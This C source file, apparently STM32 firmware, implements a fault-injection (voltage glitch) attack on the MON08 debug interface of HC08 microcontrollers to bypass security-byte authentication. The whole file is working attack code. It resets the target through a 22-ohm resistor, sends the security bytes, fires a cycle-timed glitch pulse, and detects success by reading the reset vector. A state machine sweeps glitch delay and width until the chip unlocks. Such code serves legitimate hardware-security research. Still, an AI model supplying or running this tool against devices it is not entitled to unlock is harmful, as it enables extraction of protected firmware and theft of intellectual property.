/**
 * @file    mon08_glitcher.c
 * @brief   Fault injection (glitch) attack implementation for the MON08 interface.
 * @details This module provides functions to configure, execute, and monitor 
 *          glitching attacks during the MON08 authentication sequence to bypass 
 *          security bytes on HC08 microcontrollers.
 */

#include "mon08.h"
#ifdef MON08_ENABLE_GLITCHER
#include "mon08_uart.h"
#include "main.h"
#include "dwt.h"

/**
 * @brief    Send a glitch pulse to the target
 * @details  A trigger pin is set HIGH for the specified delay and turned LOW when the pulse begins.
 * This can be used as a trigger signal for an oscilloscope to view the glitch effect.
 * @param hmon         Mon08 configuration and status structure
 * @param delay_ticks  Delay before the glitch pulse (in clock ticks)
 * @param width_ticks  Width of the glitch pulse (in clock ticks)
 */
static void _mon08_fireGlitch(Mon08_HandleTypeDef *hmon, uint32_t delay_ticks, uint32_t width_ticks) {
    if (hmon == NULL || hmon->Init == NULL) return;

    // Direct access to registers (volatile uint32_t) for faster access
    __IO uint32_t * const pBSRR_trigger  = &(hmon->Init->gpioPort_trigger->BSRR);
    __IO uint32_t * const pBSRR_glitcher = &(hmon->Init->gpioPort_glitcher->BSRR);
    
    const uint32_t set_trigger   = hmon->Init->gpioPin_trigger;
    const uint32_t reset_trigger = (uint32_t)set_trigger << 16U;
    
    const uint32_t set_glitch    = hmon->Init->gpioPin_glitcher;
    const uint32_t reset_glitch  = (uint32_t)set_glitch << 16U;

    // Enable the trigger
    *pBSRR_trigger = set_trigger;

    // Wait for the delay
    uint32_t start_tick = DWT->CYCCNT;
    while ((DWT->CYCCNT - start_tick) < delay_ticks);

    // Hard-Coded Glitch Pulse (to minimize jitter of the switch)
    switch(width_ticks) {
        case 0: break;
        case 1:
            *pBSRR_glitcher = set_glitch;
            *pBSRR_glitcher = reset_glitch; 
            break;
        case 2:
            *pBSRR_glitcher = set_glitch;
            __NOP();
            *pBSRR_glitcher = reset_glitch;
            break;
        case 3:
            *pBSRR_glitcher = set_glitch;
            __NOP(); __NOP();
            *pBSRR_glitcher = reset_glitch;
            break;
        default:
            *pBSRR_glitcher = set_glitch;
            uint32_t g_start = DWT->CYCCNT;
            while ((DWT->CYCCNT - g_start) < width_ticks);
            *pBSRR_glitcher = reset_glitch;
            break;
    }

    // Disable the trigger
    *pBSRR_trigger = reset_trigger;
    
}

/**
 * @brief Perform a glitched authentication on the target
 * @details The attack is performed by the following steps:
 *
 *           1. Reset the target
 *           2. Send the first 7 security bytes and check the echo response
 *           3. Send the last security byte
 *           4. Send a glitch pulse on the trigger pin for the specified delay and width
 *           5. Check the echo response of the last security byte
 *           6. Check the break signal
 *           7. Check the reset vector (0xFFFE). It must be different from 0xAD (return value when unauthorized)
 * @note    The target needs to be powered by an external 22-ohm resistor and the serial interface must be initialized with correct clock settings.
 * @param hmon          Mon08 configuration and status structure
 * @param delay_ticks   Delay before the glitch pulse (in clock ticks)
 * @param width_ticks   Width of the glitch pulse (in clock ticks)
 * @param code          Security bytes to be sent to the target
 * @return              Result of the attack
 */
MON08_ATTACK_STATUS _mon08_attack(Mon08_HandleTypeDef *hmon, uint32_t delay_ticks, uint32_t width_ticks, uint8_t code[8]) {
    if (hmon == NULL || hmon->Init == NULL) return 0;

    UART_HandleTypeDef *huart_mon = hmon->Init->huart_mon;
    USART_TypeDef *huart_mon_instance = huart_mon->Instance;
    uint8_t rx_byte = 0x00;

    // 1. Reset the target
    // Stop external clock generation to ensure a clean start
    mon08_setClock(hmon, hmon->state_clockFreq, MON08_CLOCK_MODE_EXTERNAL);

    // Disable MCU Power, shorting Vcc pin to GND to avoid parasitic capacitance that could mantain the Vcc line over 0.1V
    mon08_setPower(hmon, MON08_POWER_OFF);
    DWT_DelayUs(2000); // 2 ms discharge

    // The target in this phase needs to be powered by a 22-ohm resistor in series with the Vcc line.
    mon08_setPower(hmon, MON08_POWER_HIZ);
    DWT_DelayUs(200); // 200 us stabilization

    // Enable the external clock and wait for the clock to stabilize
    __disable_irq();
    mon08_setClock(hmon, hmon->state_clockFreq, MON08_CLOCK_MODE_GENERATED);
    DWT_DelayUs(hmon->state_cgmxclkT_us);
    __enable_irq();

    // 2. Send the first 7 security bytes and check the echo response
    for (int i = 0; i < 7; i++) {

        // Send the security byte
        _mon08_sendByte(huart_mon_instance, code[i]);
        
        // Read the echo response
        if (!_mon08_receiveByte(huart_mon_instance, &rx_byte, TOLERANCE(hmon->echo_timeout_duration_us))) return MON08_ATTACK_BG_COM_FAILED;
        
        // Check the echo response
        if (rx_byte != code[i]) return MON08_ATTACK_BG_ECHO_FAILED;
        
        // Delay between each byte
        DWT_DelayUs(hmon->bit_duration_us);
    }

    // 3. Send the last security byte
    _mon08_sendByte(huart_mon_instance, code[7]);

    // 4. Send glitch pulse (disable interrupts to ensure strict timing)
    __disable_irq();
    _mon08_fireGlitch(hmon, delay_ticks, width_ticks);
    __enable_irq();

    // 5. Read the echo response of the last security byte.
    // Note: The glitching function is blocking. Therefore, if the target replies with the echo 
    //       before this function completes, one might assume the echo gets lost. 
    //       In reality, the hardware UART peripheral reverts to receive mode immediately after sending the byte, 
    //       so the incoming echo is stored in the hardware RX buffer even when interrupts are disabled or blocking functions are called.
    if (!_mon08_receiveByte(huart_mon_instance, &rx_byte, TOLERANCE(hmon->echo_timeout_duration_us))) return MON08_ATTACK_AG_COM_FAILED;

    // Check the echo response of the last security byte
    if (rx_byte != code[7])             return MON08_ATTACK_AG_ECHO_FAILED;

    // 6. Check the break signal
    // Note: During the glitching the break pulse can be stretched or shortened, so the break wait and break length is increased.
    uint32_t breakLen = DWT_pulseIn(hmon->Init->gpioPort_huart_mon, 
                                    hmon->Init->gpioPin_huart_mon, 
                                    GPIO_PIN_RESET, 
                                    hmon->break_wait_us*2,          // 1.25 times the nominal value (glitching can modify the timing)
                                    hmon->break_length_us*1.25);    // 1.25 times the nominal value (glitching can modify the timing)
    
    // Most likely, if the break signal isn't detected, the device has already reset. 
    // You can uncomment the next line to avoid trying to read the memory if no break is detected, thus speeding up the attack.
    // There may be a remote possibility that the target doesn't send the break signal but still responds to the read command.
    if (breakLen == 0)                  return MON08_ATTACK_NO_BREAK;
    
    // This is a very unlikely case, but it can happen if the target hangs after the glitch, holding the serial line LOW.
    if (breakLen == UINT32_MAX)         return MON08_ATTACK_BREAK_TIMEOUT;
    
    // Wait a bit more than the usual  to make sure the target is ready to receive the read command
    DWT_DelayUs(hmon->bit_duration_us*4);

    // 7. Read the reset vector at address 0xFFFE
    uint8_t read_status = mon08_cmdRead(hmon, &rx_byte, 0xFFFE);

    if (!read_status && breakLen == 0)  return MON08_ATTACK_NO_BREAK;
    if (!read_status)                   return MON08_ATTACK_READ_FAILED;

    // If the reset vector is 0xAD, the target is still locked
    // Note: it's very unlikely that the target will return 0xAD when the authentication is successful, because 
    //       the reset vector contain the first address of the application memory that then cpu will jump to when the target is reset.
    //       An address that begin with 0xAD.. won't point to any valid memory location.
    if  (rx_byte == 0xAD)               return MON08_ATTACK_UNAUTHORIZED;

    return MON08_ATTACK_AUTHORIZED;
}


/**
 * @brief Validate the configuration and initialize the glitching FSM
 * @param hmon      Mon08 configuration and status structure
 * @param config    Glitcher parameters
 * @return 1 if the configuration is valid, 0 otherwise
 */
uint8_t mon08_beginGlitcher(Mon08_HandleTypeDef *hmon, Mon08_GlitchConfig_t *config){

    if (hmon == NULL || hmon->Init == NULL || config == NULL) return 0;
    
    // Validate and store the configuration
    if (config->delay_ticks_min > config->delay_ticks_max)              return 0;
    if (config->width_ticks_min > config->width_ticks_max)              return 0;
    if (config->delay_ticks_step == 0 || config->width_ticks_step == 0) return 0;

    hmon->glitch_config = config;
    
    // Initialize the next glitch attack parameters to the minimum values
    hmon->glitch_delay_ticks = hmon->glitch_config->delay_ticks_min;
    hmon->glitch_width_ticks = hmon->glitch_config->width_ticks_min;

    // Reset all counters to 0
    hmon->glitch_counters = (Mon08_AttackCounters_t){0};

    hmon->glitch_status = MON08_GLITCH_READY;

    return 1;

}

/**
 * @brief       Run the next iteration of the glitching attack
 * @details     This function can be called after the glitcher is initialized, and should be called periodically until the attack is completed.
 * @param hmon  Mon08 configuration and status structure
 * @return      1 if the glitcher FSM needs another iteration, 0 if the attack is completed (read hmon->glitch_status to obtain the result of the attack)
 */
uint8_t mon08_glitch(Mon08_HandleTypeDef *hmon) {

    if (hmon == NULL || hmon->Init == NULL) return 0;

    // Run only if the glitcher is initialized or if it is already running
    if (hmon->glitch_status != MON08_GLITCH_READY && hmon->glitch_status != MON08_GLITCH_RUNNING) return 0;
    hmon->glitch_status = MON08_GLITCH_RUNNING;

    uint8_t code[8] = MON08_GLITCHER_DEFAULT_CODE;

    // Randomize the security code can help to increment the entropy of the attack, but i din't find any real benefit
    #ifdef MON08_GLITCHER_RANDOMIZE_CODE
    for (int i = 0; i < 8; i++) {
        code[i] = rand() % 256;
    }
    #endif

    // Run the attack
    MON08_ATTACK_STATUS attack_status = _mon08_attack(hmon, hmon->glitch_delay_ticks, hmon->glitch_width_ticks, code);
    hmon->glitch_counters.total++;

    // Update the counters based on the attack status
    switch (attack_status) {
        case MON08_ATTACK_BG_COM_FAILED:    hmon->glitch_counters.bg_com_failed++;  break;
        case MON08_ATTACK_BG_ECHO_FAILED:   hmon->glitch_counters.bg_echo_failed++; break;
        case MON08_ATTACK_AG_COM_FAILED:    hmon->glitch_counters.ag_com_failed++;  break;
        case MON08_ATTACK_AG_ECHO_FAILED:   hmon->glitch_counters.ag_echo_failed++; break;
        case MON08_ATTACK_NO_BREAK:         hmon->glitch_counters.no_break++;       break;
        case MON08_ATTACK_BREAK_TIMEOUT:    hmon->glitch_counters.break_timeout++;  break;
        case MON08_ATTACK_READ_FAILED:      hmon->glitch_counters.read_failed++;    break;
        case MON08_ATTACK_UNAUTHORIZED:     hmon->glitch_counters.unauthorized++;   break;
        case MON08_ATTACK_AUTHORIZED:       hmon->glitch_counters.authorized++;     break;
        default: break;
    }

    // If the attack was successful, stop the glitching
    if (attack_status == MON08_ATTACK_AUTHORIZED) {
        hmon->glitch_status = MON08_GLITCH_SUCCESSFUL;
        return 0;
    }


    // Increment inner loop parameter (delay)
    hmon->glitch_delay_ticks += hmon->glitch_config->delay_ticks_step;

    // Check inner loop limits
    if (hmon->glitch_delay_ticks > hmon->glitch_config->delay_ticks_max) {
        // Reset inner loop
        hmon->glitch_delay_ticks = hmon->glitch_config->delay_ticks_min;
        // Increment outer loop parameter (width)
        hmon->glitch_width_ticks += hmon->glitch_config->width_ticks_step;
    }

    // Check outer loop limits (End of sweep)
    if (hmon->glitch_width_ticks > hmon->glitch_config->width_ticks_max) {
        hmon->glitch_status = MON08_GLITCH_UNSUCCESSFUL;
        return 0; // Sweep finished without success
    }

    return 1; // Glitching must continue
}

#endif